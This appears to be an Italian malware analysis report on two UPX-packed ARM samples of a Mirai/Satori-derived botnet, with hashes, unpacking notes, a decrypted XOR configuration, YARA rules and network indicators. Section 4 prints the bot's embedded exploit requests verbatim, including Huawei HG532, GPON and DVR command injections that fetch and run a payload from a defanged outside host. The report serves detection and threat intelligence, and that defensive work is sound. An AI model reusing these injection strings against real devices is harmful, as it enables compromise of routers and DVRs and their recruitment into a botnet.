# 31 — Mirai/Satori ARM con UPX LZMA e diffusione `.hiroshima` (`31.56.52[.]66`)

Catturati il 2026-12-14 19:21 UTC da `31.56.52[.]66:80` via Telnet (login `root`), percorso `hxxp://31[.]56[.]52[.]66/596a96cc7bf9108cd896f33c44aedc8a/db0fa4b8db0333367e9bda3ab68b8042.<arch>`. Analisi solo statica; i binari sono stati spacchettati senza eseguirli.

## 1. Sintesi

| | |
|---|---|
| Famiglia | botnet derivata da Mirai/Satori, con auto-diffusione via exploit (`huawei.selfrep`, processo `.hiroshima`). L'attribuzione a una variante precisa non è verificata |
| Piattaforma | ELF ARM 32 bit, statici; due build: `.arm` (EABI di vecchia generazione) e `.arm7` |
| Impacchettamento | UPX 3.95, metodo LZMA, con intestazione ELF `EI_OSABI` 0x61 nel `.arm` (valore usato dagli stub UPX per ARM) |
| Server payload | `31.56.52[.]66:80` |
| Exploit incorporati | UPnP Huawei (`/ctrlt/DeviceUpgrade_1`), GPON (`/GponForm/diag_Form?style/`), shell `jaws` (`/shell?cd+/tmp;…`) |

## 2. Campioni

| File | SHA-256 | Dimensione |
|---|---|---|
| `5f5e892d8f8da61f_telnet_db0fa4b8db0333367e9bda3ab68b8042.arm` | `5f5e892d8f8da61fd0c0b519275e63e65a2fa304c1d730b0988dfcd1cb9d560d` | 50324 B |
| `7e20938d263354d4_telnet_db0fa4b8db0333367e9bda3ab68b8042.arm7` | `7e20938d263354d4d638d3be795edecd292abd9e38637e7d3a468bc0c20ac4ab` | 75812 B |

Derivati (solo archivio locale, non pubblicati):

| File | SHA-256 | Dimensione |
|---|---|---|
| `db0fa4_arm_spacchettato.elf` | `c02f2c9383d9e15b99fed1195bd0d78314c9796fe148e8ea011d56f2025c4d89` | 116792 B |
| `db0fa4_arm7_spacchettato.elf` | `ffe82b26fa3c7e0ed280b0bcf68c5d7fb138658a630d59c7a4340d428a71248c` | 135588 B |

Il nome `db0fa4b8db0333367e9bda3ab68b8042` è nel percorso del server e identifica il lotto; non è l'hash del file.

## 3. Come si spacchetta

`upx -d` non è disponibile qui; lo script `script/upx_unpack.py` legge `l_info`/`p_info`/`b_info` (ogni blocco è un flusso LZMA grezzo con proprietà `lc=3 lp=0 pb=2`, dopo un'intestazione di 2 byte) e inverte il filtro ARM `0x50` (le chiamate `BL` sono memorizzate in forma assoluta). Risultato: ELF ARM validi di 116792 e 135588 byte.

## 4. Cosa fa (dalle stringhe del binario spacchettato)

- **Diffusione:** richieste HTTP verso dispositivi vulnerabili:
  - `POST /ctrlt/DeviceUpgrade_1` con una busta SOAP UPnP il cui campo `NewStatusURL` esegue `busybox wget -g 31.56.52[.]66 -l /tmp/.hiroshima -r /596a96cc…/db0fa4b8….mips; chmod 777 * /tmp/.hiroshima; /tmp/.hiroshima huawei.selfrep` (famiglia di exploit dei router Huawei HG532, CVE-2017-17215);
  - `POST /GponForm/diag_Form?style/` con `x+wget+http://31.56.52[.]66/` (GPON, CVE-2018-10561);
  - `GET /shell?cd+/tmp;rm+-r~*;wget+31.56.52[.]66/jaws;sh+/tmp/jaws` (exploit per DVR con shell web, scarica lo script `jaws`);
  - `POST /cdn-cgi/` (scopo non determinato).
  Le richieste portano `User-Agent: Hello, World` o `Hello, world`.
- **Nome e argomento di rilancio:** il bot si copia in `/tmp/.hiroshima` e si avvia con l'argomento `huawei.selfrep`.
- **Sistema:** legge `/proc/<pid>/{cmdline,comm,environ,exe,maps,stat,status,fd,task/<tid>/children}` e `/proc/net/{tcp,tcp6,udp,udp6,raw,raw6,packet}`, controlla `/etc/ld.so.preload`, esplora `/usr/bin`, `/usr/sbin`, `/usr/lib`, `/opt`, `/run`, `/dev/shm`, `/var/tmp`. Tipico di killer di processi concorrenti e di controllo anti-analisi.
- Il `.arm7` legge anche `/proc/cpuinfo`, `/proc/stat` e `/sys/devices/system/cpu`.

## 5. Rilevamento

- YARA: [`yara/angel_hiroshima_redis.yar`](../../../../yara/angel_hiroshima_redis.yar), regola `Hiroshima_Mirai_Unpacked` (sui file spacchettati) e `Hiroshima_UPX_Packed_ARM` (sul file impacchettato, per intestazione UPX con `EI_OSABI` anomalo e dimensione).
- Rete: `GET`/`POST` HTTP con le richieste elencate sopra; payload da `31.56.52[.]66` con percorso `/596a96cc7bf9108cd896f33c44aedc8a/`.

## 6. Limiti

Il ruolo di `bot[.]nulling[.]io` (sezione 7) è dedotto dalla posizione nella tabella e **non è verificato**. L'elenco dei dispositivi bersaglio è dedotto dalle richieste, non verificato su hardware reale.

## 7. Configurazione decifrata (aggiornamento 2026-12-21)

La tabella dei due file spacchettati è cifrata con XOR a 1 byte, chiave `0x04`. Il contenuto è lo stesso nelle due build:

| Offset `.arm` | Offset `.arm7` | Stringa decifrata |
|---|---|---|
| `0x1a7ac` | `0x1efec` | `bot[.]nulling[.]io` |
| `0x1a820` | `0x1f060` | `qtxbot` |
| `0x1a86c` | `0x1f0ac` | `hakai` |
| `0x1a89c` | `0x1f0dc` | `/bin/busybox UNSTABLE` |
| `0x1a8b4` | `0x1f0f4` | `UNSTABLE: applet not found` |
| `0x1a9b4` | `0x1f1f4` | `TSource Engine Query` |

`bot[.]nulling[.]io` è la prima voce, dove Mirai tiene di solito il dominio del C2. Le stringhe `UNSTABLE` e `qtxbot` compaiono anche nella tabella del campione `b17f3e2d85ea2fbc` in [35](../35_Mirai_Rhex_e_Gpon_Jaws/), con la stessa chiave: indizio di codice comune, non prova dello stesso operatore.

## Decompilazione

Ghidra 11.4.3 (headless, script `script/DecompileFiltered.java`), poi `clean_c.py`: tolti i commenti WARNING di Ghidra e, dove indicato, le funzioni di libreria.

| File in `decompiled/` | Dimensione | Cosa contiene |
|---|---:|---|
| `hiroshima_arm7_unpacked.c` | 671 KB | esportazione completa Ghidra |
| `hiroshima_arm7_unpacked.indice_funzioni.tsv` | 9 KB | indirizzo, righe, nome |
| `hiroshima_arm7_unpacked.principali.c` | 248 KB | selezione funzioni principali |
| `hiroshima_arm_unpacked.c` | 536 KB | esportazione completa Ghidra |
| `hiroshima_arm_unpacked.indice_funzioni.tsv` | 7 KB | indirizzo, righe, nome |

I due Mirai erano impacchettati con UPX: sono stati spacchettati (i file derivati (non pubblicati: binari)) e poi decompilati.
